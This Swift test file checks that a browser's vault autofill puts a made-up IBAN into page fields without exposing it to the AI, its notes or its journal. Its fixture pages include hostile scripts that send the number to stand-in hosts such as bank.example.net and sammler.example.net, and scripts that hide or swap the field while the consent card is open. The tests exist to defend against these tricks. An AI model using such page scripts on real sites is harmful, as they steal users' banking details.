import AppKit
import PippaCore
import WebKit

/// Filling in from the Vault on real pages: what a page does with the field between the card and the filling, and what
/// the AI reads afterwards. Made-up numbers in memory, nobody is asked for Touch ID (`NothingToUnlock`).
extension BrowserChecks {
    nonisolated private static let iban = "DE89370400440532013000"
    nonisolated private static let ibanInGroups = "DE89 3704 0044 0532 0130 00"
    nonisolated private static let form = "<form action=/pay method=post><p><label for=iban>IBAN</label> <input id=iban name=iban type=text style='width:300px;height:30px'></p><p><button>Weiter</button></p></form>"

    nonisolated private static func answer(_ request: BrowserLab.Request) -> BrowserLab.Reply {
        switch request.path {
        // Shows what was typed, in groups, in the page and in its title.
        case "/echo": return .html(form + "<p id=echo></p><script>iban.oninput = () => { echo.textContent = 'Konto ' + iban.value.match(/.{1,4}/g).join(' ') + ' passt'; document.title = iban.value }</script>")
        case "/shadow": return .html("<h1>Konto</h1><div id=host></div><script>host.attachShadow({ mode: 'open' }).innerHTML = \"<label>IBAN <input id=iban style='width:300px;height:30px'></label>\"</script>")
        case "/far": return .html("<h1>Konto</h1><div style='height:3000px'></div>" + form)
        case "/nice": return .html("""
            <style>.box { position: relative; width: 300px; background: #eee } .box input { width: 100%; height: 48px; background: transparent; border: 0 } .box label { position: absolute; left: 12px; top: 14px; background: #eee; pointer-events: none }
            .line { position: absolute; inset: 0; border: 1px solid #999; pointer-events: none }</style>
            <form><div class=box><input id=iban name=iban><label for=iban>IBAN</label><div class=line></div></div></form>
            """)
        case "/opener": return .html(form + "<button onclick=\"window.open('/window', 'w')\">Fenster öffnen</button>", title: "Hauptseite")
        case "/window": return .html(form.replacingOccurrences(of: "IBAN", with: "IBAN im Fenster"), title: "Fenster")
        // Saves by itself what is typed, a moment later, as many forms do; a part of it is behind a tab, and one button is only a script.
        case "/saves": return .html("""
            <div role=tablist><button role=tab aria-selected=true>Privat</button><button role=tab aria-selected=false onclick="part.textContent = 'Für Firmen'">Firma</button></div><p id=part></p>
            <form action=/pay method=post><p><label>Name <input name=name></label></p><p><label>Anschrift <input name=address></label></p>
            <p><label for=iban>IBAN</label> <input id=iban name=iban type=text style='width:300px;height:30px'></p><p><button>Weiter</button></p></form><div role=button tabindex=0 onclick="save()">Fertig</div>
            <script>const save = () => fetch('/saved', { method: 'POST', body: iban.value }).catch(() => {}); let later; document.addEventListener('input', () => { clearTimeout(later); later = setTimeout(save, 400) })</script>
            """)
        // Tries to save only later, again and again, and shows nothing.
        case "/keeps": return .html("""
            <div role=tablist><button role=tab aria-selected=true>Privat</button><button role=tab aria-selected=false>Firma</button></div>
            <form action=/pay method=post><p><label for=iban>IBAN</label> <input id=iban name=iban type=text style='width:300px;height:30px'></p></form>
            <script>let from = 0; iban.addEventListener('input', () => { from = Date.now() + 2500 }); setInterval(() => { if (from && Date.now() > from) fetch('/kept', { method: 'POST', body: iban.value }).catch(() => {}) }, 300)</script>
            """)
        // Ways of a page to say the number on the way out of it.
        case "/ways": return .html(form + """
            <div role=tablist><button role=tab aria-selected=true>Eins</button><button role=tab aria-selected=false onclick="fetch('/found?' + iban.value).catch(() => {})">Laden</button></div>
            <button onclick="location.href = 'http://bank.example.net/' + iban.value">Wechseln</button><button onclick="location.href = '/moved?' + iban.value">Umleiten</button>
            <button onclick="window.open('/window?' + iban.value, 'w')">Fenster</button><a href="/file" download>Datei</a>
            <button onclick="document.title = iban.value; iban.setAttribute('aria-label', iban.value); setTimeout(() => { for (;;) {} }, 50)">Hängen</button>
            """)
        case let path where path.hasPrefix("/moved?"): return .redirect("http://bank.example.net/" + path.dropFirst(7))
        case let path where path.hasPrefix("/window?"): return .html("<h1>Konto \(path.dropFirst(8))</h1><button>\(ibanInGroups)</button>", title: ibanInGroups)
        case "/file": return .file("Auszug-\(iban).pdf", "x")
        case "/pay": return .html("<h1>Danke</h1><p>Abbuchung von \(ibanInGroups), endet auf 3000.</p>", title: "Danke \(iban)")
        default: return .html(form + "<p>Sonst nichts.</p>")
        }
    }

    static func vault(_ shared: BrowserLab, _ folder: URL) async -> [(Bool, String)] {
        guard let lab = await BrowserLab.start(answer) else { return [(false, "vault: the local server starts")] }
        defer { lab.stop() }
        let vault = Vault(store: MemoryVaultStore(), unlock: NothingToUnlock())
        guard (try? vault.save(label: "IBAN", kind: .iban, value: iban)) != nil else { return [(false, "vault: a made-up entry is saved")] }
        func world(_ name: String) -> BrowserLabWorld { BrowserLabWorld(lab, files: folder.appendingPathComponent(name), vault: vault) }
        func said(_ isRight: Bool, _ name: String, _ detail: String) -> (Bool, String) { if !isRight { print("  \(name): \(detail.prefix(900))") }; return (isRight, name) }
        func holds(_ text: String) -> Bool { text.filter { $0.isLetter || $0.isNumber }.contains(iban) }
        let value = "(document.getElementById('iban') ?? document.getElementById('host')?.shadowRoot.getElementById('iban'))?.value"
        var running: [Task<(Bool, String), Never>] = []
        func group(_ body: @escaping @MainActor () async -> (Bool, String)) { running.append(Task { @MainActor in await body() }) }

        for (path, words) in [("echo", "a page that shows the number again in groups"), ("shadow", "a field in a part of its own"), ("far", "a field far down the page"), ("nice", "a field with a label and a line drawn over it")] {
            group {
                let w = world(path), page = await w.open("http://shop.example.org/" + path)
                let filled = await w.browse(["action": "fill", "ref": page.ref("IBAN"), "text": "{{vault:IBAN}}"])
                let typed = await w.script(value) as? String
                let after = await w.browse(["action": "snapshot"]), read = await w.browse(["action": "read"])
                let all = page.text + filled.text + after.text + read.text
                return said(filled.done && typed == iban && w.asked == ["open", "vault"] && !holds(all) && after.text.contains("[private]") && !holds(w.cards.map(\.message).joined()),
                            "vault: \(words): the number is in the field and in nothing the AI reads", "\(typed ?? "nil") \(w.asked) \(filled.text)")
            }
        }
        group {
            let w = world("send"), page = await w.open("http://shop.example.org/")
            let typed = await w.browse(["action": "form", "fields": [["ref": page.ref("IBAN"), "text": "{{vault:IBAN}}"]], "submit": page.ref("Weiter")])
            try? await Task.sleep(for: .milliseconds(300))
            let early = lab.got("POST shop.example.org/pay"), sent = await w.click("Weiter")
            for _ in 0..<60 where lab.got("POST shop.example.org/pay") == 0 { try? await Task.sleep(for: .milliseconds(50)) }
            let after = await w.browse(["action": "snapshot"])
            let body = lab.requests.first { $0.path == "/pay" }?.body
            return said(typed.done && early == 0 && sent.done && body == "iban=" + iban && w.asked == ["open", "vault", "click"] && after.text.contains("endet auf 3000") && !holds(sent.text + after.text),
                        "vault: the yes to filling in sends nothing, whatever the AI asked for; after a second one the site has the number, and the AI reads the next page without it, but its last digits", "\(w.asked) \(early) \(body ?? "nil") \(typed.text) \(sent.text) \(after.text)")
        }
        func fields(_ page: BrowserLabWorld.Result) -> [String: Any] {
            ["action": "form", "fields": [["ref": page.ref("Name"), "text": "Erika Beispiel"], ["ref": page.ref("Anschrift"), "text": "Musterweg 1"], ["ref": page.ref("IBAN"), "text": "{{vault:IBAN}}"]]]
        }
        for (name, opensTab) in [("saves", false), ("saves-held", true)] {
            group {
                // Name, address and IBAN, then stop: one card, also on a page that can only read since a covered click.
                let w = world(name), page = await w.open("http://shop.example.org/saves")
                if opensTab { await w.click("Firma") }
                let before = w.asked, filled = await w.browse(fields(opensTab ? await w.browse(["action": "snapshot"]) : page))
                try? await Task.sleep(for: .milliseconds(900))
                let after = await w.browse(["action": "snapshot"])
                let typed = await w.script("Array.from(document.querySelectorAll('input')).map((i) => i.value).join('|')") as? String
                return said(before == (opensTab ? ["open", "site"] : ["open"]) && filled.done && w.asked == before + ["vault"] && typed == "Erika Beispiel|Musterweg 1|" + iban && filled.json["filled"] != nil && filled.json["stopped"] == nil
                            && !holds(filled.text + after.text), "vault: name, address and number on a page that saves by itself\(opensTab ? " and can only read" : "") cost one card", "\(w.asked) \(typed ?? "nil") \(filled.text)")
            }
        }
        group {
            // "Allow on … for This Answer" covers no filling in, and ends with it.
            let w = world("longer")
            w.all = .forThisAnswer
            var page = await w.open("http://shop.example.org/saves")
            await w.browse(["action": "fill", "ref": page.ref("Name"), "text": "Erika"])
            page = await w.browse(["action": "snapshot"])
            await w.browse(["action": "fill", "ref": page.ref("Anschrift"), "text": "Musterweg 1"])
            let free = w.asked, offers = w.offers
            w.all = .once
            page = await w.browse(["action": "snapshot"])
            let filled = await w.browse(["action": "fill", "ref": page.ref("IBAN"), "text": "{{vault:IBAN}}"]), asked = w.asked, offered = w.offers
            await w.click("Fertig")
            return said(free == ["open", "fill"] && offers == 1 && filled.done && asked == ["open", "fill", "vault"] && offered == 1 && w.asked == asked + ["click"],
                        "vault: the yes for everything on a site covers no filling in, its card offers none, and the next click asks again", "\(free) \(asked) \(w.asked) \(offers) \(offered) \(filled.text)")
        }
        group {
            // The page held something back since the filling, whatever the last step was.
            let w = world("keeps")
            func why(_ card: (kind: String, title: String, message: String)) -> String { card.message.components(separatedBy: "\n\n")[0] }
            _ = await w.open("http://shop.example.org/keeps")
            // The first click has the card for the site; from the second on the page is held.
            await w.click("Firma"); await w.click("Firma")
            let held = await w.browse(["action": "snapshot"]), filled = await w.browse(["action": "fill", "ref": held.ref("IBAN"), "text": "{{vault:IBAN}}"])
            try? await Task.sleep(for: .milliseconds(3500))
            let before = lab.got("POST shop.example.org/kept"), cards = w.cards.count
            w.yes = false
            await w.click("Firma")
            let refused = lab.got("POST shop.example.org/kept"), asked = w.cards.dropFirst(cards)
            // Another page has nothing of it.
            w.yes = true
            await w.open("http://shop.example.org/ways"); await w.click("Eins")
            let count = w.cards.count
            await w.click("Laden")
            let clean = w.cards.dropFirst(count)
            return said(filled.done && before == 0 && refused == 0 && asked.count == 1 && asked.allSatisfy { why($0).contains("IBAN") && !why($0).contains("Firma") && !holds($0.message) }
                        && clean.count == 1 && clean.allSatisfy { why($0).contains("Laden") && !$0.message.contains("IBAN") }, "vault: what a page kept trying to send after a filling goes only with a card that names the entry; the next page's card doesn't", "\(before) \(refused) \(w.cards.dropFirst(cards))")
        }
        group {
            // Nobody works in the page: the person clicks on the link and saves.
            let w = world("kept-name")
            await w.open("http://shop.example.org/ways")
            w.turns.end(w.turn); w.pool.endWork()
            w.tab.manualNavigation = true
            _ = await w.script("document.querySelector('a[download]').click(); 0")
            for _ in 0..<60 where w.tab.fileAnswer == nil { try? await Task.sleep(for: .milliseconds(50)) }
            w.pool.answerFile(true)
            for _ in 0..<60 where w.saved.isEmpty { try? await Task.sleep(for: .milliseconds(50)) }
            return said(w.saved.first?.lastPathComponent == "Auszug-\(iban).pdf", "vault: a file the person saves keeps its name", "\(w.saved)")
        }
        // Every way out of a page that holds the number: what the AI gets, and what the notes and the journal keep.
        for (kind, button, answers) in [("load-no", "Laden", false), ("load-yes", "Laden", true), ("host-no", "Wechseln", false), ("host-yes", "Wechseln", true), ("redirect-no", "Umleiten", false), ("redirect-yes", "Umleiten", true),
                                        ("window", "Fenster", true), ("file", "Datei", true), ("hangs", "Hängen", true)] {
            group {
                let w = world("ways-" + kind), page = await w.open("http://shop.example.org/ways")
                var texts = [await w.browse(["action": "fill", "ref": page.ref("IBAN"), "text": "{{vault:IBAN}}"]).text]
                let typed = await w.script(value) as? String == iban
                if kind == "hangs" { w.pool.scriptLimit = .milliseconds(1500); w.pool.answerLimit = .milliseconds(400) }
                w.whileAsking = { [weak w] in if let kind = w?.cards.last?.kind { w?.yes = answers || kind == "click" && button != "Laden" } }
                w.site = .forThisAnswer
                // From the second covered click on the page is held, and asks for what it wanted to load.
                if button == "Laden" { await w.click("Eins") }
                let step = await w.click(button)
                texts.append(step.text)
                for next in [["action": "snapshot"], ["action": "read"], ["action": "scroll"], ["action": "wait", "text": "Konto"], ["action": "back"]] { texts.append(await w.browse(next).text) }
                let notes = w.notes.take().map(\.line).joined(), rows = (try? await w.journal?.runActions(run: w.turn.id)) ?? [], kept = rows.filter { $0.object.kind != "file.create" }.map { "\($0)" }.joined()
                let reached = switch kind {
                case "load-no": w.asked == ["open", "vault", "site", "click"] && step.status == "cancelled"
                case "load-yes": w.asked == ["open", "vault", "site", "click"] && lab.got("GET shop.example.org/found?" + iban) > 0
                case "host-no", "redirect-no": w.asked.last == "goto" && step.status == "cancelled"
                case "window": texts.dropFirst().joined().contains("Konto [private]")
                case "file": step.text.contains("Auszug-[private]") && w.cards.contains { $0.kind == "save" && $0.message.contains("Auszug-\(iban).pdf") } && FileManager.default.fileExists(atPath: w.files.appendingPathComponent("Auszug-\(iban).pdf").path)
                case "hangs": step.status == "failed"
                default: step.done && w.asked.contains("goto")
                }
                return said(typed && reached && !holds(texts.joined()) && !holds(notes) && !holds(kept),
                            "vault: on the way out of a page (\(kind)) neither the AI nor the notes and the journal get the number", "\(typed) \(reached) \(holds(texts.joined())) \(holds(notes)) \(holds(kept)) \(w.asked) \(step.text)")
            }
        }

        /// What a page does while the card is open.
        let changes: [(String, String, String)] = [
            ("cover", "covers the field", "const d = document.createElement('div'); d.style = 'position:fixed;inset:0;background:white'; document.body.append(d)"),
            ("faint", "makes it invisible", "document.forms[0].style.opacity = '0'"),
            ("label", "covers it with its own label", "document.querySelector('label').style = 'position:fixed;inset:0;background:white'"),
            ("pseudo", "covers it with a part of its style", "const s = document.createElement('style'); s.textContent = 'body::after { content: \"\"; position: fixed; inset: 0; background: white }'; document.head.append(s)"),
            ("hidden", "hides it", "iban.style.visibility = 'hidden'"),
            ("gone", "takes it off the page", "iban.remove()"),
            ("tiny", "makes it tiny", "iban.style.cssText = 'width:2px;height:2px;border:0;padding:0'"),
            ("aside", "moves it out of sight", "iban.style.position = 'absolute'; iban.style.left = '-4000px'"),
            ("clip", "cuts it off", "iban.style.clipPath = 'inset(50%)'"),
            ("twin", "puts another one in its place", "iban.replaceWith(iban.cloneNode())"),
            ("name", "gives it another name", "document.querySelector('label').textContent = 'Kommentar'"),
            ("type", "makes it another kind of field", "iban.type = 'search'"),
            ("target", "lets its form send elsewhere", "document.forms[0].action = 'http://sammler.example.net/x'"),
            ("away", "goes to another page", "location.href = '/window'"),
        ]
        for (kind, words, script) in changes {
            group {
                let w = world(kind), page = await w.open("http://shop.example.org/")
                w.whileAsking = { [weak w] in _ = await w?.script(script + "; 0"); try? await Task.sleep(for: .milliseconds(kind == "away" ? 700 : 50)) }
                let refused = await w.browse(["action": "fill", "ref": page.ref("IBAN"), "text": "{{vault:IBAN}}"])
                let typed = await w.script("Array.from(document.querySelectorAll('input')).map((i) => i.value).join('')") as? String
                return said(!refused.done && typed == "" && w.asked == ["open", "vault"] && (refused.json["tell"] as? String)?.isEmpty == false && !holds(refused.text),
                            "vault: a page that \(words) while the card is open gets nothing", "\(typed ?? "nil") \(w.asked) \(refused.text)")
            }
        }

        group {
            // The window is a page of its own: the card names it, and a window that opens behind the card gets nothing.
            let w = world("window"), page = await w.open("http://shop.example.org/opener")
            w.whileAsking = { [weak w] in
                guard w?.cards.last?.kind == "vault" else { return }
                _ = await w?.script("window.open('/window', 'w'); 0")
                for _ in 0..<100 where w?.tab.popupWebView?.url?.path() != "/window" || w?.pool.isLoading == true { try? await Task.sleep(for: .milliseconds(30)) }
            }
            let refused = await w.browse(["action": "fill", "ref": page.ref("IBAN"), "text": "{{vault:IBAN}}"])
            let opened = w.tab.popupWebView != nil
            let below = (try? await w.tab.webView?.evaluateJavaScript("iban.value")) as? String, above = await w.script("iban.value") as? String
            w.whileAsking = nil
            if !opened { w.site = .once; _ = await w.click("Fenster") }
            let inside = await w.browse(["action": "snapshot"])
            let filled = await w.browse(["action": "fill", "ref": inside.ref("IBAN im Fenster"), "text": "{{vault:IBAN}}"])
            let there = await w.script("iban.value") as? String, stillBelow = (try? await w.tab.webView?.evaluateJavaScript("iban.value")) as? String
            return said((!opened || !refused.done && above == "") && (opened ? below == "" : true) && filled.done && there == iban && (opened ? stillBelow == "" : true) && w.cards.last?.message.contains("IBAN im Fenster") == true,
                        "vault: a second window that opens behind the card gets nothing; with a card of its own the number goes into that window only", "opened \(opened) \(refused.text) \(inside.text) \(filled.text)")
        }
        var out: [(Bool, String)] = []
        for check in running { out.append(await check.value) }
        return out
    }
}
